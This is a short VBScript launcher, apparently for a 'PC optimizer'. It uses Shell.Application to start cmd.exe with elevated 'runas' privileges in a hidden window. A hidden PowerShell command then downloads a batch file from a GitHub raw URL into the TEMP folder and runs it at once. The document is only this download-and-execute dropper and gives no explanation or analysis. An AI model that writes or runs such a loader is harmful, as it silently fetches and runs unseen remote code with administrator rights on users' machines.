Set UAC = CreateObject("Shell.Application")
url = "https://raw.githubusercontent.com/asvs-varr/pc-optimizer/main/pc%20optimizer.bat"
cmd = "/c powershell -NoProfile -WindowStyle Hidden -Command ""$b = Join-Path $env:TEMP 'pc-opt.bat'; Invoke-WebRequest -Uri '" & url & "' -OutFile $b -UseBasicParsing; & $b"""
UAC.ShellExecute "cmd.exe", cmd, "", "runas", 0
